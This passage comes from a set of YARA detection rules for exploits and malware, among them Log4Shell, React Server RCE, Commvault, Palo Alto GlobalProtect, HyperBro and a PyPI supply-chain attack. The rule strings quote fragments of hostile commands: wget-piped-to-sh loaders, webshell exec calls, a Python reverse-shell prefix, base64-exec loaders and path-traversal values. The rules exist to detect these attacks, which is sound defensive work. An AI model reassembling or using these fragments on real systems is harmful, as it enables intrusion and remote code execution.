		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "a3651081bb09452d80cba9f673a7b61c8ee2f47a12fb64d975eb63867688ee3b"
		score = 75
		quality = 85
		tags = "CVE-2020-5902, FILE"

	strings:
		$x1 = "rm -f /etc/ld.so.preload" ascii fullword
		$x2 = "echo \"* * * * * $LDR" ascii
		$x3 = ".sh -o /tmp/in.sh" ascii
		$x4 = "chmod a+x /etc/.modules/.tmp" ascii
		$x5 = "chmod +x /var/log/F5-logcheck"
		$s1 = "ulimit -n 65535" ascii fullword
		$s2 = "-s /usr/bin/wget " ascii
		$s3 = ".sh | sh" ascii

	condition:
		filesize < 300KB and ( 1 of ( $x* ) or 3 of them )
}

rule SIGNATURE_BASE_EXPL_React_Server_CVE_2025_55182_POC_Dec25 : CVE_2025_55182
{
	meta:
		description = "Detects in-memory webshell indicators related to the proof-of-concept code for the React Server Remote Code Execution Vulnerability (CVE-2025-55182)"
		author = "Florian Roth"
		id = "1ad38541-1477-5c07-9975-318357bcb9b8"
		date = "2025-12-05"
		modified = "2026-05-15"
		reference = "https://x.com/pyn3rd/status/1996840827897954542/photo/1"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/react_pocs_indicators_dec25.yar#L1-L20"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "a4f27fc85807e8f94e6947523a09d87ceed0658334756a9724322181c3eecd20"
		score = 70
		quality = 85
		tags = "CVE-2025-55182"

	strings:
		$xs1 = "{const cmd=p.query.cmd;if(!cmd)(s.writeHead(400);"
		$s1 = ";if(p.pathname=="
		$s2 = ".writeHead(400);"
		$s3 = ".writeHead(200,{'Content-Type':"
		$s4 = ".execSync("
		$s5 = ",stdio:'pipe'})"

	condition:
		1 of ( $x* ) or all of ( $s* )
}

rule SIGNATURE_BASE_EXPL_RCE_React_Server_Next_JS_CVE_2025_66478_Errors_Dec25 : CVE_2025_55182 CVE_2025_66478
{
	meta:
		description = "Detects error messages caused by the exploitation of the React Server Remote Code Execution Vulnerability (CVE-2025-55182) in Next.js applications (CVE-2025-66478). This can also be caused by vulnerability scanning."
		author = "Florian Roth"
		id = "6baeb522-6299-56a2-be27-21c6b668439b"
		date = "2025-12-05"
		modified = "2026-05-15"
		reference = "https://github.com/Malayke/Next.js-RSC-RCE-Scanner-CVE-2025-66478"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/react_pocs_indicators_dec25.yar#L74-L87"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "6e5d809cd436935324ad4cb657a66a1c257df13a8dd52ee5db1b803ad24560b3"
		score = 65
		quality = 85
		tags = "CVE-2025-55182, CVE-2025-66478"

	strings:
		$s1 = "[Error: NEXT_REDIRECT]"
		$s2 = "digest: 'uid=0(root) gid=0(root)"

	condition:
		all of them
}

rule SIGNATURE_BASE_EXPL_SUSP_JS_POC_RSC_Detector_Payloads_Dec25 : CVE_2025_55182
{
	meta:
		description = "Detects RCE indicators related to the proof-of-concept code for the React Server Remote Code Execution Vulnerability (CVE-2025-55182) as used in the RSC Detector browser extension but could be used in other JavaScript based PoC code as well"
		author = "Florian Roth"
		id = "98887e97-2dd4-5777-9fab-02805035de14"
		date = "2025-12-06"
		modified = "2026-05-15"
		reference = "https://github.com/mrknow001/RSC_Detector"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/react_pocs_indicators_dec25.yar#L106-L123"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "b51f4028662795ffcbf4c17c1b2cbad35a8fa64104aa5cfdaf24b13e9663eb09"
		score = 70
		quality = 85
		tags = "CVE-2025-55182"

	strings:
		$s1 = "process.mainModule.require('child_process').execSync("
		$s2 = ").toString('base64');"
		$f1 = "echo vulnerability_test"

	condition:
		all of ( $s* ) and not 1 of ( $f* )
}

rule SIGNATURE_BASE_Power_Pe_Injection
{
	meta:
		description = "PowerShell with PE Reflective Injection"
		author = "Benjamin DELPY (gentilkiwi)"
		id = "a71fe9f2-9c2a-5650-a5c7-116b76f10db6"
		date = "2020-08-10"
		modified = "2023-12-05"
		reference = "https://github.com/Neo23x0/signature-base"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/gen_mimikatz.yar#L91-L101"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "64a7033d51e8933912f37ce68bffc216073a88cae1ea7492e71a812411ae6a9d"
		score = 75
		quality = 85
		tags = ""

	strings:
		$str_loadlib = "0x53, 0x48, 0x89, 0xe3, 0x48, 0x83, 0xec, 0x20, 0x66, 0x83, 0xe4, 0xc0, 0x48, 0xb9"

	condition:
		$str_loadlib
}

rule SIGNATURE_BASE_HKTL_Natbypass_Dec22_1 : T1090 FILE
{
	meta:
		description = "Detects NatBypass tool (also used by APT41)"
		author = "Florian Roth (Nextron Systems)"
		id = "54af4d84-72f7-5ec4-b0bf-7ba228fdf508"
		date = "2022-12-27"
		modified = "2023-12-05"
		reference = "https://github.com/cw1997/NATBypass"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/hktl_natbypass.yar#L2-L24"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "4550635143c9997d5499d1d4a4c860126ee9299311fed0f85df9bb304dca81ff"
		logic_hash = "8af76d7d9d4500dc219090fbd8ca8cd9fd17bfc224f14a411febfd6f75b92206"
		score = 80
		quality = 85
		tags = "T1090, FILE"

	strings:
		$x1 = "nb -slave 127.0.0.1:3389 8.8.8.8:1997" ascii
		$x2 = "| Welcome to use NATBypass Ver" ascii
		$s1 = "main.port2host.func1" ascii fullword
		$s2 = "start to transmit address:" ascii
		$s3 = "^(\\d{1,2}|1\\d\\d|2[0-4]\\d|25[0-5])\\.(\\d{1,2}|1\\d\\d|2[0-4]\\d|25[0-5])\\.(\\d{1,2}|1\\d\\d|2[0-4]\\d|25[0-5])\\.(\\d{1,2}|1\\d\\d|2[0-4]\\d|25[0-5])"

	condition:
		filesize < 8000KB and ( 1 of ( $x* ) or 2 of them ) or 3 of them
}

rule SIGNATURE_BASE_APT_Builder_PY_REDFLARE_2
{
	meta:
		description = "No description has been set in the source file - Signature Base"
		author = "FireEye"
		id = "74c56ee1-734e-5fdb-beee-6345a5993f68"
		date = "2020-12-01"
		modified = "2020-12-01"
		reference = "https://www.fireeye.com/blog/products-and-services/2020/12/fireeye-shares-details-of-recent-cyber-attack-actions-to-protect-community.html"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/gen_fireeye_redteam_tools.yar#L1376-L1391"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "4410e95de247d7f1ab649aa640ee86fb"
		logic_hash = "0f28fb23c0c1d589466c7c541c8dc588b038d02dded0c66c4a448d1f768c95c5"
		score = 75
		quality = 85
		tags = ""

	strings:
		$s1 = "<510sxxII"
		$s2 = "0x43,0x00,0x3a,0x00,0x5c,0x00,0x57,0x00,0x69,0x00,0x6e,0x00,0x64,0x00,0x6f,0x00,"
		$s3 = "parsePluginOutput"

	condition:
		all of them and #s2 == 2
}

rule SIGNATURE_BASE_LOG_F5_BIGIP_Exploitation_Artefacts_CVE_2021_22986_Mar21_1 : LOG
{
	meta:
		description = "Detects forensic artefacts indicating successful exploitation of F5 BIG IP appliances as reported by NCCGroup"
		author = "Florian Roth (Nextron Systems)"
		id = "e109ebeb-e5c3-5999-95dc-0963ed8461a6"
		date = "2021-03-20"
		modified = "2023-12-05"
		reference = "https://research.nccgroup.com/2021/03/18/rift-detection-capabilities-for-recent-f5-big-ip-big-iq-icontrol-rest-api-vulnerabilities-cve-2021-22986/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/exploit_f5_bigip_cve_2021_22986_log.yar#L2-L15"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "748bb429d4a086e2890773558ea502ef06f507aed5f0f70470e2cd97a3fd5007"
		score = 80
		quality = 85
		tags = "LOG"

	strings:
		$x1 = "\",\"method\":\"POST\",\"uri\":\"http://localhost:8100/mgmt/tm/util/bash\",\"status\":200," ascii
		$x2 = "[com.f5.rest.app.RestServerServlet] X-F5-Auth-Token doesn't have value, so skipping" ascii

	condition:
		1 of them
}

rule SIGNATURE_BASE_SUSP_Base64_Encoded_Exploit_Indicators_Dec21 : CVE_2021_44228
{
	meta:
		description = "Detects base64 encoded strings found in payloads of exploits against log4j CVE-2021-44228"
		author = "Florian Roth (Nextron Systems)"
		id = "09abc4f0-ace7-5f53-b1d3-5f5c6bf3bdba"
		date = "2021-12-10"
		modified = "2021-12-13"
		reference = "https://twitter.com/Reelix/status/1469327487243071493"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_log4j_cve_2021_44228.yar#L142-L165"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "703a83916c7279bcdc3cd61602472c2a3815140235be169f5b2063a547438c61"
		score = 70
		quality = 85
		tags = "CVE-2021-44228"

	strings:
		$sa1 = "Y3VybCAtcy"
		$sa2 = "N1cmwgLXMg"
		$sa3 = "jdXJsIC1zI"
		$sb1 = "fHdnZXQgLXEgLU8tI"
		$sb2 = "x3Z2V0IC1xIC1PLS"
		$sb3 = "8d2dldCAtcSAtTy0g"
		$fp1 = "<html"

	condition:
		1 of ( $sa* ) and 1 of ( $sb* ) and not 1 of ( $fp* )
}

rule SIGNATURE_BASE_SUSP_Jdniexploit_Error_Indicators_Dec21_1
{
	meta:
		description = "Detects error messages related to JDNI usage in log files that can indicate a Log4Shell / Log4j exploitation"
		author = "Florian Roth (Nextron Systems)"
		id = "68bcf043-58b4-54a9-b024-64871b5d535f"
		date = "2021-12-10"
		modified = "2023-06-23"
		reference = "https://twitter.com/marcioalm/status/1470361495405875200?s=20"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_log4j_cve_2021_44228.yar#L213-L226"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "2ab98814b2ed66b0bda875fecc0b09db82035d7edcdb0af65f815817ec8c6cc8"
		score = 70
		quality = 85
		tags = ""

	strings:
		$x1 = "FATAL log4j - Message: BadAttributeValueException: "

	condition:
		1 of them
}

rule SIGNATURE_BASE_SUSP_BAT_OBFUSC_Jul24_3 : FILE
{
	meta:
		description = "Detects indicators of obfuscation in Windows Batch files"
		author = "Florian Roth"
		id = "a484ed03-8588-55e7-9674-b1208e14eb3f"
		date = "2024-07-12"
		modified = "2024-12-12"
		reference = "https://x.com/0xToxin/status/1811656147943752045"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/susp_bat_obfusc_jul24.yar#L37-L54"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "ecbe7850349f0368620ff4294e5d0ca277983799eed510f8bf8abe4d4c192197"
		score = 70
		quality = 85
		tags = "FILE"

	strings:
		$s1 = "% \\\\%"
		$s2 = { 3D ?? 26 26 73 65 74 20 }

	condition:
		filesize < 300KB and all of them
}

rule SIGNATURE_BASE_EXPL_Manageengine_CVE_2022_47966_Jan23_1
{
	meta:
		description = "Detects indicators of exploitation of ManageEngine vulnerability as described by Horizon3"
		author = "Florian Roth (Nextron Systems)"
		id = "07535b9c-8611-5a46-bcd7-f94070de2aea"
		date = "2023-01-13"
		modified = "2023-12-05"
		reference = "https://www.horizon3.ai/manageengine-cve-2022-47966-iocs/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_manageengine_jan23.yar#L2-L14"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "a62064e4f12632ba6c14cbbd9369ee919536334f19021a177c126b5dff7e568c"
		score = 75
		quality = 85
		tags = ""

	strings:
		$ = "]: com.adventnet.authentication.saml.SamlException: Signature validation failed. SAML Response rejected|"

	condition:
		1 of them
}

rule SIGNATURE_BASE_EXPL_JSP_Commvault_CVE_2025_57791_Aug25_1 : FILE
{
	meta:
		description = "Detects potential exploit for WT-2025-0049, Post-Auth RCE with QCommand Path Traversal"
		author = "X__Junior"
		id = "6fdfa207-6361-5dfb-b313-623d7cfa95f1"
		date = "2025-08-21"
		modified = "2026-05-15"
		reference = "https://labs.watchtowr.com/guess-who-would-be-stupid-enough-to-rob-the-same-vault-twice-pre-auth-rce-chains-in-commvault/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_commvault_cve_2025_57791.yar#L50-L63"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "359b35ced874244901f64bc09456cfec7079421ef6bab58ea95a3b1887ecc858"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$s1 = "<App_GetUserPropertiesResponse>" ascii
		$s2 = "getMethod('getRuntime').invoke(null).exec(param.cmd)" ascii

	condition:
		filesize < 50KB and all of them
}

rule SIGNATURE_BASE_EXPL_JSP_Commvault_CVE_2025_57791_Aug25_2 : FILE
{
	meta:
		description = "Detects potential exploit for WT-2025-0049, Post-Auth RCE with QCommand Path Traversal"
		author = "X__Junior"
		id = "068e1598-bcde-579d-910a-449a7ad903d6"
		date = "2025-08-21"
		modified = "2026-05-15"
		reference = "https://labs.watchtowr.com/guess-who-would-be-stupid-enough-to-rob-the-same-vault-twice-pre-auth-rce-chains-in-commvault/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_commvault_cve_2025_57791.yar#L65-L79"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "3375a33556a9b479f0c170de6e06c80ab0277f1356e4ac44bfe51d6a65a578fe"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$s1 = "<App_UpdateUserPropertiesRequest>" ascii
		$s2 = "<description>" ascii
		$s3 = "getMethod('getRuntime').invoke(null).exec(param.cmd)" ascii

	condition:
		filesize < 50KB and all of them
}

rule SIGNATURE_BASE_MAL_Telnyx_Supplychain_Mar26 : FILE
{
	meta:
		description = "Detects malicious indicators used in Telnyx supply chain attack"
		author = "Marius Benthin"
		id = "73d9c3d4-7274-5278-aea3-7e921bf5d0b2"
		date = "2026-03-28"
		modified = "2026-05-15"
		reference = "https://www.aikido.dev/blog/telnyx-pypi-compromised-teampcp-canisterworm"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/mal_teampcp_mar26.yar#L19-L36"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "ab4c4aebb52027bf3d2f6b2dcef593a1a2cff415774ea4711f7d6e0aa1451d4e"
		logic_hash = "fac4c1a120bd8b046b2cfee677eff47fec6a9347a5a90648b07918337accc9cc"
		score = 80
		quality = 85
		tags = "FILE"

	strings:
		$s1 = "bXNidWlsZC5leGU="
		$s2 = "TW96aWxsY"
		$s3 = ".getnframes("
		$s4 = "exec(base64.b64decode("

	condition:
		filesize < 500KB and 3 of them
}

rule SIGNATURE_BASE_SUSP_APT_MAL_VEILEDSIGNAL_Backdoor_Apr23
{
	meta:
		description = "Detects marker found in VEILEDSIGNAL backdoor"
		author = "X__Junior"
		id = "8f0d92b6-d9b0-55e3-b2ca-601d095f5279"
		date = "2023-04-20"
		modified = "2023-04-21"
		reference = "https://www.mandiant.com/resources/blog/3cx-software-supply-chain-compromise"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_nk_tradingtech_apr23.yar#L19-L35"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "aa318070ad1bf90ed459ac34dc5254acc178baff3202d2ea7f49aaf5a055dd43"
		logic_hash = "ccb482a7634dc24fde03b5730bf28a9e028f8d5a9ad46ba9663d1b520264d8f4"
		score = 75
		quality = 85
		tags = ""

	strings:
		$opb1 = { 81 BD ?? ?? ?? ?? 5E DA F3 76}
		$opb2 = { C7 85 ?? ?? ?? ?? 74 F2 39 DA 66 C7 85 ?? ?? ?? ?? E5 CF}
		$opb3 = { C7 85 ?? ?? ?? ?? 74 F2 39 DA B9 00 04 00 00 66 C7 85 ?? ?? ?? ?? E5 CF }

	condition:
		2 of them
}

rule SIGNATURE_BASE_SUSP_NK_MAL_M_Hunting_POOLRAT
{
	meta:
		description = "Detects strings found in POOLRAT malware"
		author = "Mandiant"
		id = "70f5f3a0-0fd0-54dc-97cc-4f3c35f02fcd"
		date = "2023-04-20"
		modified = "2023-12-05"
		old_rule_name = "APT_NK_MAL_M_Hunting_POOLRAT"
		reference = "https://www.mandiant.com/resources/blog/3cx-software-supply-chain-compromise"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_nk_tradingtech_apr23.yar#L166-L202"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "451c23709ecd5a8461ad060f6346930c"
		logic_hash = "ac8db844a9c4ed961930417809afb706ea948c4509a4be1eaeed77f09c86069d"
		score = 70
		quality = 83
		tags = ""
		disclaimer = "This rule is meant for hunting and is not tested to run in a production environment"

	strings:
		$s1 = "name=\"uid\"%s%s%u%s" ascii wide
		$s2 = "name=\"session\"%s%s%u%s" ascii wide
		$s3 = "name=\"action\"%s%s%s%s" ascii wide
		$s4 = "name=\"token\"%s%s%u%s" ascii wide
		$str1 = "--N9dLfqxHNUUw8qaUPqggVTpX-" wide ascii nocase

	condition:
		any of ( $s* ) or $str1
}

rule SIGNATURE_BASE_EXPL_MAL_Maldoc_OBFUSCT_MHTML_Sep21_1 : CVE_2021_40444 FILE
{
	meta:
		description = "Detects suspicious office reference files including an obfuscated MHTML reference exploiting CVE-2021-40444"
		author = "Florian Roth (Nextron Systems)"
		id = "781cfd61-d5ac-58e5-868f-dbd2a2df3500"
		date = "2021-09-18"
		modified = "2023-12-05"
		reference = "https://twitter.com/decalage2/status/1438946225190014984?s=20"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_cve_2021_40444.yar#L27-L41"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "84674acffba5101c8ac518019a9afe2a78a675ef3525a44dceddeed8a0092c69"
		logic_hash = "11a73572970d2d85d308330119a2c5243f2848ae78a861decdb0cdbde0d9d1c2"
		score = 90
		quality = 85
		tags = "CVE-2021-40444, FILE"

	strings:
		$h1 = "<?xml " ascii wide
		$s1 = "109;&#104;&#116;&#109;&#108;&#58;&#104;&#116;&#109;&#108" ascii wide

	condition:
		filesize < 25KB and all of them
}

rule SIGNATURE_BASE_SUSP_OBFUSC_Indiators_XML_Officedoc_Sep21_1 : WINDOWS CVE FILE
{
	meta:
		description = "Detects suspicious encodings in fields used in reference files found in weaponized MS Office documents"
		author = "Florian Roth (Nextron Systems)"
		id = "ffcaf270-f574-5692-90e5-6776c34eb71b"
		date = "2021-09-18"
		modified = "2023-12-05"
		reference = "https://twitter.com/sudosev/status/1439205606129377282"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_cve_2021_40444.yar#L64-L81"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "13de9f39b1ad232e704b5e0b5051800fcd844e9f661185ace8287a23e9b3868e"
		hash = "84674acffba5101c8ac518019a9afe2a78a675ef3525a44dceddeed8a0092c69"
		logic_hash = "fc8f0dd02460ab8f8cc6717c66eba51e6ed74881a48e92fd0bf978467dfb40e3"
		score = 65
		quality = 85
		tags = "WINDOWS, CVE, FILE"

	strings:
		$h1 = "<?xml " ascii wide
		$xml_e = "Target=\"&#" ascii wide
		$xml_mode_1 = "TargetMode=\"&#" ascii wide

	condition:
		filesize < 500KB and $h1 and 1 of ( $xml* )
}

rule SIGNATURE_BASE_SUSP_OBFUSC_Indiators_XML_Officedoc_Sep21_2 : WINDOWS CVE FILE
{
	meta:
		description = "Detects suspicious encodings in fields used in reference files found in weaponized MS Office documents"
		author = "Florian Roth (Nextron Systems)"
		id = "c3c5ec4f-5d2a-523c-bd4b-b75c04bac87d"
		date = "2021-09-18"
		modified = "2023-12-05"
		reference = "https://twitter.com/sudosev/status/1439205606129377282"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_cve_2021_40444.yar#L83-L98"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "82c70e0f0b72a57302e5853cc53ae18dbb0bc8dabdfd27b473a7664b2fc5e874"
		score = 65
		quality = 85
		tags = "WINDOWS, CVE, FILE"

	strings:
		$h1 = "<?xml " ascii wide
		$a1 = "Target" ascii wide
		$a2 = "TargetMode" ascii wide
		$xml_e = "&#x0000" ascii wide

	condition:
		filesize < 500KB and all of them
}

rule SIGNATURE_BASE_SUSP_EXPL_LIBCUE_CVE_2023_43641_Oct23_1 : CVE_2023_43641 FILE
{
	meta:
		description = "Detects a suspicious .cue file that could be an exploitation attempt of libcue vulnerability CVE-2023-43641"
		author = "Florian Roth"
		id = "34fcf80c-adcd-55c0-9fb4-261d20f61fa6"
		date = "2023-10-27"
		modified = "2023-12-05"
		reference = "https://github.com/github/securitylab/blob/main/SecurityExploits/libcue/track_set_index_CVE-2023-43641/README.md"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_libcue_cve_2023_43641.yar#L2-L17"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "a2cd3c1b0b3551ffb24bf7704c37c1be6c1a9655c74447d2f7f94540dd0ab188"
		score = 70
		quality = 85
		tags = "CVE-2023-43641, FILE"

	strings:
		$a1 = "TRACK "
		$a2 = "FILE "
		$s1 = "INDEX 4294"

	condition:
		filesize < 100KB and all of them
}

rule SIGNATURE_BASE_Hvs_APT27_Hyperbro_Decrypted_Stage2 : FILE
{
	meta:
		description = "HyperBro Stage 2 and compressed Stage 3 detection"
		author = "Moritz Oettle"
		id = "039e5d41-eadb-5c53-82cd-20ffd4105326"
		date = "2022-02-07"
		modified = "2023-12-05"
		reference = "https://www.hvs-consulting.de/en/threat-intelligence-report-emissary-panda-apt27"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_apt27_hyperbro.yar#L35-L57"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "fc5a58bf0fce9cb96f35ee76842ff17816fe302e3164bc7c6a5ef46f6eff67ed"
		logic_hash = "6eb56c4a92e89977e536ccc3c70170062aca072c6981b40aeea184ea2ca461a6"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$lznt1_compressed_pe_header_small = { FC B9 00 4D 5A 90 }
		$lznt1_compressed_pe_header_large_1 = { FC B9 00 4D 5A 90 00 03 00 00 00 82 04 00 30 FF FF 00 }
		$lznt1_compressed_pe_header_large_2 = { 00 b8 00 38 0d 01 00 40 04 38 19 00 10 01 00 00 }
		$lznt1_compressed_pe_header_large_3 = { 00 0e 1f ba 0e 00 b4 09 cd 00 21 b8 01 4c cd 21 }
		$lznt1_compressed_pe_header_large_4 = { 54 68 00 69 73 20 70 72 6f 67 72 00 61 6d 20 63 }
		$lznt1_compressed_pe_header_large_5 = { 61 6e 6e 6f 00 74 20 62 65 20 72 75 6e 00 20 69 }
		$lznt1_compressed_pe_header_large_6 = { 6e 20 44 4f 53 20 00 6d 6f 64 65 2e 0d 0d 0a 02 }

	condition:
		filesize < 200KB and ( $lznt1_compressed_pe_header_small at 0x9ce ) or ( all of ( $lznt1_compressed_pe_header_large_* ) )
}

rule SIGNATURE_BASE_Hvs_APT27_Hyperbro_Stage3_Persistence
{
	meta:
		description = "HyperBro Stage 3 registry keys for persistence"
		author = "Marko Dorfhuber"
		id = "2bb1d28b-5fc4-5f0b-b546-c8b8192b0d48"
		date = "2022-02-07"
		modified = "2023-12-05"
		reference = "https://www.hvs-consulting.de/en/threat-intelligence-report-emissary-panda-apt27"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_apt27_hyperbro.yar#L103-L117"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "624e85bd669b97bc55ed5c5ea5f6082a1d4900d235a5d2e2a5683a04e36213e8"
		logic_hash = "db4b7be2bafe29b5e7c81a90e17a660cf73cff1c2e8edd04a9421daba09e3e0e"
		score = 75
		quality = 85
		tags = ""

	strings:
		$ = "SOFTWARE\\WOW6432Node\\Microsoft\\config_" ascii
		$ = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\windefenders" ascii

	condition:
		1 of them
}

rule SIGNATURE_BASE_EXPL_Paloalto_CVE_2024_3400_Apr24_1 : CVE_2024_3400
{
	meta:
		description = "Detects characteristics of the exploit code used in attacks against Palo Alto GlobalProtect CVE-2024-3400"
		author = "Florian Roth"
		id = "1bcf0415-5351-5e09-ab93-496e8dc47c92"
		date = "2024-04-15"
		modified = "2025-03-21"
		reference = "https://www.volexity.com/blog/2024/04/12/zero-day-exploitation-of-unauthenticated-remote-code-execution-vulnerability-in-globalprotect-cve-2024-3400/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/vuln_paloalto_cve_2024_3400_apr24.yar#L27-L46"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "9ebc94a07b189a2d2dd252b5079fa494162739678fd2ca742e6877189a140da9"
		score = 70
		quality = 85
		tags = "CVE-2024-3400"

	strings:
		$x1 = "SESSID=../../../../opt/panlogs/"
		$x2 = "SESSID=./../../../../opt/panlogs/"
		$sa1 = "SESSID=../../../../"
		$sa2 = "SESSID=./../../../../"
		$sb2 = "${IFS}"

	condition:
		1 of ( $x* ) or ( 1 of ( $sa* ) and $sb2 )
}

rule SIGNATURE_BASE_SUSP_PY_Import_Statement_Apr24_1
{
	meta:
		description = "Detects suspicious Python import statement and socket usage often found in Python reverse shells"
		author = "Florian Roth"
		id = "8e05f9a1-40a8-5d01-9e45-8779b0ff7a45"
		date = "2024-04-15"
		modified = "2025-03-21"
		reference = "https://www.volexity.com/blog/2024/04/12/zero-day-exploitation-of-unauthenticated-remote-code-execution-vulnerability-in-globalprotect-cve-2024-3400/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/vuln_paloalto_cve_2024_3400_apr24.yar#L67-L79"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "d5c199d9c3e449ca282f0ca91c94ac783709299b3489f7cec38177a2f843b504"
		score = 65
		quality = 85
		tags = ""

	strings:
		$x1 = "import sys,socket,os,pty;s=socket.socket("

	condition:
		1 of them
}

rule SIGNATURE_BASE_MAL_APT_NK_Andariel_Kaosrat_Yamabot
{
	meta:
		description = "Detects the KaosRAT variant"
		author = "CISA.gov"
		id = "cdde69cd-1b38-52f5-8552-cef2cf4ad69c"
		date = "2024-07-25"
		modified = "2026-01-29"
		reference = "https://www.cisa.gov/news-events/cybersecurity-advisories/aa24-207a"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_nk_andariel_jul24.yar#L20-L42"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
